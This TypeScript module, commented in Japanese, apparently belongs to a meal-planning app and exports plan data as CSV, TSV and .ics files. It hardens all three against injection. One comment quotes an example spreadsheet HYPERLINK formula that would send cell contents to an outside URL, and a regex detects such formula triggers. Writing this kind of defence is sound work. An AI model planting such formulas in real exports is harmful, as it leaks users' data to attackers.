import { addDaysIso } from './date';

// 外部出力の変換ロジック（#11）。フレームワーク非依存・副作用なしの純粋関数（toMarkdown と同じ方針）。
// 「表形式（CSV/TSV）」と「カレンダー（.ics）」の“形式の正しさ”をここに閉じ込めてテスト可能にする。
// 日本語ラベルを要する行/イベントの組み立ては lib/exporters.ts が担う（core はコード名を持たないため）。

// --- 区切り形式（CSV / TSV） ---

// 表計算ソフト（Excel / Google スプレッドシート / LibreOffice）は、= + - @ や TAB・CR で始まるセルを
// **数式として解釈して実行する**。料理名に `=HYPERLINK("http://…"&A1,"…")` と入れておくと、
// 書き出した CSV を開いた人の他セルの中身が外部 URL へ送られる（DDE が有効な環境ではさらに広い）。
//
// 「自分で入れた文字列を自分の手元で開くだけ」なら自業自得だが、このアプリはそうではない:
// **同期コード（lib/sync.ts）の pull で他端末から入った plan.days が、そのまま planRows → CSV に載る**。
// 同期コードは PII を持たない代わりに当てられる余地があり、pull 側は中身の文字列を検証していない
// （archive は同期に載らないので、この経路は planRows 側だけ）。
// 書き出し側で無害化しないと、受け取った側が表計算で開いた時点で実行される。
//
// RFC 4180 の引用符では防げない。`"=1+1"` は取り込み時に引用が外れ、残った `=1+1` が数式になる。
// LF も含めるのは、CR を危険と判断した以上 LF を除く根拠が無いため（取り込み側が行頭の空白類を
// 落とすと、残った = が先頭に来る）。CSV では引用の中に収まり、TSV では空白へ潰れるので追加コストは無い。
const FORMULA_TRIGGER = /^[=+\-@\t\r\n]/;

// 数値そのもの（負数・小数・指数表記を含む）は数式ではないので素通しし、取り込み先で数値のまま扱えるようにする。
// SV(つ) や買い物リストの数量がこの経路（String(number)）で来るため、ここを潰すと表計算で集計できなくなる。
// 指数表記まで見るのは String(-1e-7) が '-1e-7'、String(-1e21) が '-1e+21' になるため
// （これを弾くと数量が文字列化して集計できない。reviewer 指摘 2026-08-06）。
const PLAIN_NUMBER = /^-?\d+(?:\.\d+)?(?:[eE][+-]?\d+)?$/;

/**
 * セルが数式として実行されないようにする（CSV インジェクション対策）。
 * 先頭にアポストロフィを足す OWASP の定石。表計算側はこれを「以下は文字列」の印として解釈する。
 * 取り込むソフトによってはアポストロフィが見えるが、実行されないことを優先する。
 */
function neutralizeFormula(value: string): string {
  return FORMULA_TRIGGER.test(value) && !PLAIN_NUMBER.test(value) ? `'${value}` : value;
}

// CSV フィールドのエスケープ（RFC 4180）: " , 改行 を含む値は " で囲み、内部の " は "" にする。
function escapeCsvField(value: string): string {
  return /[",\r\n]/.test(value) ? `"${value.replace(/"/g, '""')}"` : value;
}

/** 2次元配列を CSV 文字列にする（RFC 4180・行区切りは CRLF）。Excel/スプレッドシートが取り込める。 */
export function toCsv(rows: string[][]): string {
  return rows
    .map((row) => row.map((cell) => escapeCsvField(neutralizeFormula(cell))).join(','))
    .join('\r\n');
}

/**
 * 2次元配列を TSV 文字列にする（行区切りは LF）。TSV はフィールド内エスケープを持たないため、
 * セル内のタブ・改行は空白へ潰して区切りの破綻を防ぐ（表計算貼り付け用途で十分）。
 * 貼り付け先も表計算なので、CSV と同じく数式の無害化を通す。
 */
export function toTsv(rows: string[][]): string {
  return rows
    .map((row) => row.map((cell) => neutralizeFormula(cell).replace(/[\t\r\n]+/g, ' ')).join('\t'))
    .join('\n');
}

// --- カレンダー（iCalendar / .ics）。外部カレンダーアプリへ渡す書き出しで、
//     アプリ内の月グリッド表示（core/calendar.ts）とは別系統・依存関係なし。 ---

/** .ics の1予定（終日）。start は ISO 日付（YYYY-MM-DD）。 */
export interface IcsEvent {
  uid: string;
  start: string;
  summary: string;
  description: string;
}

// iCalendar テキストのエスケープ（RFC 5545 3.3.11）: \ ; , と改行をエスケープする。
// **単独の CR も潰す**。CSV 側と同じく、料理名は同期の pull 経由で他端末から入り得る値で、
// unfold を /\r\n|\n|\r/ で行うパーサでは単独 CR が行区切りになり、DESCRIPTION に続けて
// 任意のプロパティや VEVENT を注入できてしまう（reviewer 指摘 2026-08-06）。
function escapeIcsText(value: string): string {
  return (
    value
      .replace(/\\/g, '\\\\')
      .replace(/;/g, '\\;')
      .replace(/,/g, '\\,')
      .replace(/\r\n|\r|\n/g, '\\n')
      // CR/LF 以外の制御文字は RFC 5545 の TEXT で不許可。厳格なパーサ（Apple/Outlook）は
      // 1文字あるだけでファイル全体を読めなくなる——「書き出せたのに取り込めない」という
      // 静かな失敗になるので落とす。料理名は貼り付け由来の文字が混ざり得る入力
      //（reviewer 指摘 2026-08-06）。TAB は実用上よく混ざるので空白へ寄せる。
      .replace(/\t/g, ' ')
      // 範囲はコードポイントで書く（生の制御文字をソースに置くと目視も diff も効かない）。
      .replace(/[\u0000-\u0008\u000b\u000c\u000e-\u001f\u007f]/g, '')
  );
}

/** ISO 日付（YYYY-MM-DD）を .ics の DATE 値（YYYYMMDD）へ。 */
function toIcsDate(iso: string): string {
  return iso.replace(/-/g, '');
}

// RFC 5545 3.1: content line は75オクテットを超えないよう、超える手前で CRLF+空白へ折る
// （長い日本語 DESCRIPTION でも厳格なパーサ＝Apple/Outlook 等が壊れないように）。UTF-8 の文字境界は割らない。
function foldIcsLine(line: string): string {
  const encoder = new TextEncoder();
  let folded = '';
  let octets = 0;
  for (const char of line) {
    const charOctets = encoder.encode(char).length;
    if (octets + charOctets > 75) {
      folded += '\r\n ';
      octets = 1; // 継続行の先頭空白ぶん
    }
    folded += char;
    octets += charOctets;
  }
  return folded;
}

/**
 * 終日予定の集合を iCalendar（.ics）文字列にする。行区切りは CRLF（RFC 5545）。
 * 各予定は終日（DTSTART;VALUE=DATE 〜 翌日 DTEND）。dtstamp は生成時刻（YYYYMMDDTHHMMSSZ）を注入する
 * （現在時刻依存を UI 層に留め、この関数を純粋・決定的に保つため）。
 */
export function toIcs(events: IcsEvent[], dtstamp: string): string {
  const lines = ['BEGIN:VCALENDAR', 'VERSION:2.0', 'PRODID:-//komameshi//meal-plan//JP', 'CALSCALE:GREGORIAN'];
  for (const event of events) {
    lines.push(
      'BEGIN:VEVENT',
      // UID も同じエスケープを通す。今は uid を組み立てる planIcsEvents が ISO 日付しか入れないが、
      // その保証は2モジュール離れた検証（core/date）にあり、ここからは見えない（reviewer 指摘 2026-08-06）。
      `UID:${escapeIcsText(event.uid)}`,
      `DTSTAMP:${dtstamp}`,
      `DTSTART;VALUE=DATE:${toIcsDate(event.start)}`,
      `DTEND;VALUE=DATE:${toIcsDate(addDaysIso(event.start, 1))}`,
      `SUMMARY:${escapeIcsText(event.summary)}`,
      `DESCRIPTION:${escapeIcsText(event.description)}`,
      'END:VEVENT',
    );
  }
  lines.push('END:VCALENDAR');
  return lines.map(foldIcsLine).join('\r\n');
}
